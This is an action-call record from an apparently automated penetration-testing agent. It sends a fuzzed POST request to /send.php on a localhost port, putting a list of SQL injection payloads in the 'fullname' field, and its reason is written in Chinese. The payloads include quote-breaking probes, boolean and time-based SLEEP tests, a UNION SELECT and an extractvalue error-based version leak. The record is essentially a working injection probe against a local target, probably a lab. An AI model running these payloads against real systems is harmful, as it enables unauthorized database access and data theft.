# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"fullname 数组绕过形态：fullname[]= 承载 SQL 载荷并观察 line 39/61/71 报错或回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1200,"max-requests":14,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nmessage=9\u0026email=e\u0026phone=1\u0026subject=s\u0026fullname={{params(v)}}","redirect-times":0,"timeout":20,"variables":{"v":["x","x'","x\"","x'-- -","x' AND '1'='1","x' AND '1'='2","x' AND SLEEP(3)-- -","x' UNION SELECT 1,2,3,4-- -","x' AND extractvalue(1,concat(0x7e,version()))-- -","x) AND SLEEP(3)-- -","x'||(SELECT SLEEP(3))||'"]}},"identifier":"fullname_array_sqli"}
```

